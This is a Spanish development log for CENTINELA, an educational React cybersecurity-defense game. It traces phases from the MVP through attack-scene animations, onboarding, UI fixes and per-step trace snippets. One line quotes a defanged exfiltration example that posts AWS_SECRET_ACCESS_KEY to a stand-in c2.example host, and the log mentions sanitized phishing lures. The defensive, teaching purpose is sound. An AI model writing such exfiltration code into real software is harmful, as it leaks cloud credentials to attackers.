# CENTINELA — Development Prompts

Historial de prompts y decisiones de desarrollo del juego, en orden cronológico.
Cada entrada resume qué se pidió, qué decisiones se tomaron y qué se entregó.

Contenido siempre **conceptual y orientado a la defensa**: comandos benignos o
representaciones *defanged* (`*.example`), nunca payloads funcionales, exploits ni
plantillas de phishing desplegables.

---

## Prompt 1 — Spec del juego + plan por fases (MVP)

Prompt maestro (Rol / Objetivo / Contexto / Instrucciones / Restricciones / Formato)
pidiendo CENTINELA: juego de estrategia por turnos de **defensa** de ciberseguridad en
React con estética de consola SOC, donde cada amenaza enfrentada entrega una ficha
educativa conceptual (cómo funciona / vector / defensa). Audiencia: desarrolladores con
sesgo serverless / Node.js / AWS. Incluía un plan por fases (Fase 0 scaffold → Fase 4
cierre del MVP, con AttackScene y extensiones diferidas).

**Decisión de alcance:** la spec pedía un proyecto completo Vite + React + TS + pnpm, que
choca con la convención del repo (juego de un solo archivo, sin build). Se confirmó con el
usuario construir **el proyecto Vite completo dentro del repo igualmente**.

**Entregado (MVP, Fases 0–4):**
- Vite + React 18 + TypeScript (estricto, `noUncheckedIndexedAccess`), pnpm con versiones fijas.
- 5 controles defensivos: SBOM, pinning + integridad, MFA, CI/CD endurecido, backups inmutables.
- 5 amenazas sesgadas a serverless/Node/AWS: npm postinstall malicioso, typosquatting,
  robo de token CI/CD, phishing a desarrollador, ransomware de doble extorsión.
- `resolveThreat()` — lógica de daño pura y aislada con tres desenlaces
  (mitigado / parcial / brecha), con tests unitarios (6 casos).
- Bucle por sprints con presupuesto (5 sprints, costo creciente), inteligencia opcional
  para revelar el vector antes de resolver.
- `ThreatCard` educativa (cómo / vector / defensa) + `ThreatManual` navegable.
- Overlays de victoria/derrota, estética SOC oscura tipo terminal.

**Nota de configuración:** pnpm v11 bloqueaba el script de instalación de esbuild; se
resolvió con `verify-deps-before-run=false` en `.npmrc` + `pnpm.onlyBuiltDependencies`.

---

## Prompt 2 — "Puedes iniciar el juego para probar"

Se levantó el dev server (`vite --host`) y se verificó que sirve (`HTTP 200`) y transforma
TSX correctamente. Disponible en `http://localhost:5173/`.

---

## Prompt 3 — "Continuar con la Fase 5" (AttackScene)

Invocada la skill `attack-scene-engine`. Se construyó la capa de animación declarativa.

**Entregado:**
- Tipos de escena (`SceneNode` / `SceneStep` / `PayloadKind` / `AttackScene`) en `types.ts`.
- `src/data/scenes.ts` — las 5 escenas como **datos puros** (`threatId → scene`).
- `src/components/AttackScene.tsx` — animador SVG + `requestAnimationFrame`, controles
  play / pausa / paso ⏮⏭ / repetir, ritmo gobernado por `TRAVEL`/`PAUSE`.
- Enganche doble: en el debrief (`ThreatCard`) y en el manual con "▶ Ver escena de ataque".
- Semántica de color del payload: ámbar = carga, violeta = control/C2, rojo = exfiltración;
  los nodos que caen (`step.falls`) pulsan en rojo.

**Invariante respetada:** las escenas son solo datos; `resolveThreat()` y la economía
quedan intactos (lógica de daño separada de la de animación).

---

## Prompt 4 — Onboarding (diseño de producto / motion)

Prompt de diseñador de producto pidiendo el flujo de onboarding previo al juego (estética
SOC, animaciones con propósito, 3–5 pasos, saltable, accesible).

**Aclaración:** el prompt asumía el canvas de "Claude Design"; se entregó en su lugar el
onboarding **implementado de verdad** como componente React en el proyecto.

**Entregado:**
- `src/components/Onboarding.tsx` — overlay de 4 pasos: Contexto · Cómo se juega · La
  amenaza · Las reglas; con Saltar, Atrás/Siguiente, dots y CTA "Iniciar primera partida".
  Navegación por teclado (Esc / ← / →).
- Microinteracciones con propósito: typewriter en consola, presupuesto descontándose al
  invertir (pip que se enciende), `AttackScene` reusada para "la amenaza", desenlaces con
  entrada escalonada.
- `src/hooks/usePrefersReducedMotion.ts` — hook reactivo; con reduced-motion el typewriter
  y el contador saltan al estado final y `AttackScene` no interpola el viaje.
- Flag "ya visto" en `localStorage['centinela.onboarded.v1']`; botón "? Intro" para re-verlo.
- Accesibilidad: `role="dialog"`/`aria-modal`, dots como `role="tab"`, color nunca como
  único canal de información.

---

## Prompt 5 — Diagnóstico de UI (Manual + trace) y aplicación del plan

Prompt de ingeniero frontend / UX pidiendo diagnosticar dos problemas y entregar tareas
priorizadas; luego se pidió **aplicar todo el plan**.

**Problema 1 — Manual.** Causa raíz: `.manual-list` (grid) heredaba `align-items: stretch`,
así que la ficha colapsada se estiraba a la altura de su vecina expandida (hueco vacío). El
estado ya estaba keyed por id (no era el problema).
- Fix `align-items: start` en `.manual-list`.
- `ThreatManual` pasó a acordeón **multi-apertura** (`openIds: Set<string>`); una sola
  escena de ataque anima a la vez (perf).

**Problema 2 — trace (bitácora).** Faltaba un rastro ligero entre pasos.
- `AttackScene` muestra una **bitácora telemétrica** acumulada: una línea monoespaciada por
  salto recorrido (`steps.slice(0, step+1)`), sincronizada con el paso, con autoscroll.
- Tag de tipo coloreado + marcador textual "◀ actual" (no depende solo del color),
  `role="log"` + `aria-live="polite"`.

---

## Prompt 6 — Trace por paso enriquecido (snippet defanged)

Pedido: por paso, un "trace" concreto y conceptual (comando representativo o fragmento
ilustrativo), ligero y colapsable.

**Decisión de modelo:** el one-liner de la bitácora se renombró a `note`; el campo `trace`
quedó para el **snippet** (1–3 líneas).

**Entregado:**
- `types.ts` — `StepTrace { label, lines }`; `SceneStep` gana `note?` (bitácora) y
  `trace?: StepTrace` (snippet).
- `scenes.ts` — snippet defanged en cada paso de las 5 escenas:
  comandos benignos reales (`npm install`, `npm publish`, `npm run build`),
  representaciones defanged con dominios `*.example`
  (`fetch("http://c2.example/i", { body: env.AWS_SECRET_ACCESS_KEY })`),
  y señuelos de phishing **saneados** que resaltan las señales de alerta
  (remitente falsificado, urgencia, dominio impostor `login.empresa-falsa.example`).
- `AttackScene.tsx` — toggle "⌄ Ver trace del paso" (colapsado por defecto, persistente
  entre pasos); bloque `<figure>` con caption (tipo + label) y `<pre>` de líneas, acento de
  borde con el color del payload. Sin transiciones nuevas (reduced-motion cubierto), alto
  contraste, tipo como texto además del color.

---

## Estado del proyecto

- **Fases 0–5 completas** + onboarding + fixes de UI (Manual y trace) + snippets por paso.
- Verificación recurrente en cada entrega: `tsc --noEmit` limpio, `vitest` 6/6, `vite build`
  OK, dev server `HTTP 200` con HMR.
- Puntos de extensión, semántica de color e ideas de v2 documentados en [README.md](README.md).
